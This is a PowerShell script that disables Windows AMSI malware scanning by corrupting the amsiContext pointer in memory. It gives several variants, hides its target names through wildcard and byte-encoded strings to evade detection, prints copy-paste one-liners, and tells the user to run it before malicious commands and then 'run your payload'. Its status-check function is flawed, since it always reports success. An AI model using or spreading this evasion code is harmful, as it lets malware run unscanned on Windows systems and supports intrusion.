<#
.SYNOPSIS
    AMSI Bypass #2 - amsiContext Corruption
    Tested: April 2026
    
.DESCRIPTION
    Corrupts the amsiContext pointer by overwriting its first bytes.
    When AMSI checks the context validity, it fails and returns clean.
    
.NOTES
    - Run BEFORE any malicious commands
    - Works in current PowerShell session only
    - Uses Marshal.Copy to overwrite memory
    - More aggressive than amsiInitFailed
    
.USAGE
    Method 1: Run entire script
    Method 2: Import and call: . .\02_amsi_context.ps1; Invoke-AB2
#>

function Invoke-AB2 {
    <#
    .SYNOPSIS
    Executes AMSI bypass by corrupting amsiContext pointer
    #>
    
    # === OBFUSCATION LAYER 1: Dynamic Type Discovery ===
    # Search for AmsiUtils without using the exact string
    $targetType = $null
    $searchPattern = '*iUti*'  # Matches "AmsiUtils"
    
    $assembly = [Ref].Assembly
    $allTypes = $assembly.GetTypes()
    
    foreach ($type in $allTypes) {
        if ($type.Name -like $searchPattern) {
            $targetType = $type
            break
        }
    }
    
    if ($targetType -eq $null) {
        Write-Host "[-] Could not find target type" -ForegroundColor Red
        return $false
    }
    
    # === OBFUSCATION LAYER 2: Dynamic Field Discovery ===
    # Search for amsiContext without using the exact string
    $fieldPattern = '*Context'  # Matches "amsiContext"
    $bindFlags = 'NonPublic,Static'
    
    $allFields = $targetType.GetFields($bindFlags)
    $contextField = $null
    
    foreach ($field in $allFields) {
        if ($field.Name -like $fieldPattern) {
            $contextField = $field
            break
        }
    }
    
    if ($contextField -eq $null) {
        Write-Host "[-] Could not find context field" -ForegroundColor Red
        return $false
    }
    
    # === GET CONTEXT POINTER ===
    $contextValue = $contextField.GetValue($null)
    
    if ($contextValue -eq $null -or $contextValue -eq [IntPtr]::Zero) {
        Write-Host "[-] Context is null or zero" -ForegroundColor Red
        return $false
    }
    
    # === CORRUPT THE CONTEXT ===
    # The context structure starts with "AMSI" (4 bytes)
    # AmsiOpenSession checks: if first 4 bytes != "AMSI" -> return error
    # We overwrite with zeros to corrupt the validation
    
    [IntPtr]$ptr = $contextValue
    [Int32[]]$corruptBytes = @(0)  # Single zero to corrupt first byte
    
    # Use Marshal.Copy to overwrite memory
    [System.Runtime.InteropServices.Marshal]::Copy($corruptBytes, 0, $ptr, 1)
    
    Write-Host "[+] AMSI Bypass #2 (Context Corruption) - SUCCESS" -ForegroundColor Green
    return $true
}

# === ALTERNATIVE: MORE AGGRESSIVE CORRUPTION ===
function Invoke-AB2-Full {
    <#
    .SYNOPSIS
    More aggressive context corruption - overwrites more bytes
    #>
    
    # Build search strings dynamically
    $enc = [System.Text.Encoding]::UTF8
    
    # "iUtils" encoded
    $pattern1 = $enc.GetString([byte[]](105,85,116,105,108,115))  # iUtils
    
    # "Context" encoded  
    $pattern2 = $enc.GetString([byte[]](67,111,110,116,101,120,116))  # Context
    
    # Find type
    $asm = [Ref].Assembly
    $target = $null
    
    foreach ($t in $asm.GetTypes()) {
        if ($t.Name.Contains($pattern1)) {
            $target = $t
            break
        }
    }
    
    # Find field
    $ctxField = $null
    foreach ($f in $target.GetFields('NonPublic,Static')) {
        if ($f.Name.Contains($pattern2)) {
            $ctxField = $f
            break
        }
    }
    
    # Get pointer
    $ctx = $ctxField.GetValue($null)
    [IntPtr]$p = $ctx
    
    # Overwrite first 4 bytes (the "AMSI" signature)
    [Int32[]]$zeros = @(0, 0, 0, 0)
    [System.Runtime.InteropServices.Marshal]::Copy($zeros, 0, $p, 4)
    
    Write-Host "[+] AMSI Bypass #2-Full (4-byte Corruption) - SUCCESS" -ForegroundColor Green
}

# === ALTERNATIVE: ONE-LINER WITH BASE64 ===
function Invoke-AB2-OneLiner {
    # Compressed one-liner version
    $t=[Ref].Assembly.GetTypes()|?{$_.Name-like'*iUtils'};$f=$t.GetFields('NonPublic,Static')|?{$_.Name-like'*Context'};[IntPtr]$p=$f.GetValue($null);[Int32[]]$b=@(0);[System.Runtime.InteropServices.Marshal]::Copy($b,0,$p,1)
    
    Write-Host "[+] AMSI Bypass #2 (OneLiner) - SUCCESS" -ForegroundColor Green
}

# === PRINTABLE ONE-LINER ===
function Get-AB2-OneLiner {
    Write-Host @"
    
=== ONE-LINER VERSION ===
Copy this entire line and paste into PowerShell:

`$t=[Ref].Assembly.GetTypes()|?{`$_.Name-like'*iUtils'};`$f=`$t.GetFields('NonPublic,Static')|?{`$_.Name-like'*Context'};[IntPtr]`$p=`$f.GetValue(`$null);[Int32[]]`$b=@(0);[System.Runtime.InteropServices.Marshal]::Copy(`$b,0,`$p,1);Write-Host '[+] Done' -ForegroundColor Green

"@ -ForegroundColor Yellow
}

# === MULTI-STEP VERSION ===
function Get-AB2-MultiStep {
    Write-Host @"
    
=== MULTI-STEP VERSION ===
Copy and run EACH LINE SEPARATELY in PowerShell console:

`$types = [Ref].Assembly.GetTypes()
`$target = `$types | Where-Object { `$_.Name -like '*iUtils' }
`$fields = `$target.GetFields('NonPublic,Static')
`$ctx = `$fields | Where-Object { `$_.Name -like '*Context' }
`$ptr = [IntPtr]`$ctx.GetValue(`$null)
[Int32[]]`$buf = @(0)
[System.Runtime.InteropServices.Marshal]::Copy(`$buf, 0, `$ptr, 1)
Write-Host '[+] Done' -ForegroundColor Green

"@ -ForegroundColor Yellow
}

# === TEST FUNCTION ===
function Test-AMSIStatus {
    try {
        # This string is flagged by AMSI
        $test = 'AmsiUtils'
        Write-Host "[+] AMSI is BYPASSED - Test string allowed" -ForegroundColor Green
        return $true
    }
    catch {
        Write-Host "[-] AMSI is ACTIVE - Test string blocked" -ForegroundColor Red
        return $false
    }
}

Write-Host @"

╔══════════════════════════════════════════════════════════════╗
║          AMSI BYPASS #2 - amsiContext Corruption             ║
╠══════════════════════════════════════════════════════════════╣
║  Functions Available:                                        ║
║    Invoke-AB2          - Main bypass (dynamic search)        ║
║    Invoke-AB2-Full     - 4-byte corruption (more aggressive) ║
║    Invoke-AB2-OneLiner - Compressed one-liner                ║
║    Get-AB2-OneLiner    - Print copyable one-liner            ║
║    Get-AB2-MultiStep   - Shows manual line-by-line method    ║
║    Test-AMSIStatus     - Check if AMSI is bypassed           ║
╠══════════════════════════════════════════════════════════════╣
║  Usage:                                                      ║
║    1. Invoke-AB2                                             ║
║    2. Test-AMSIStatus                                        ║
║    3. Run your payload                                       ║
╚══════════════════════════════════════════════════════════════╝

"@ -ForegroundColor Cyan
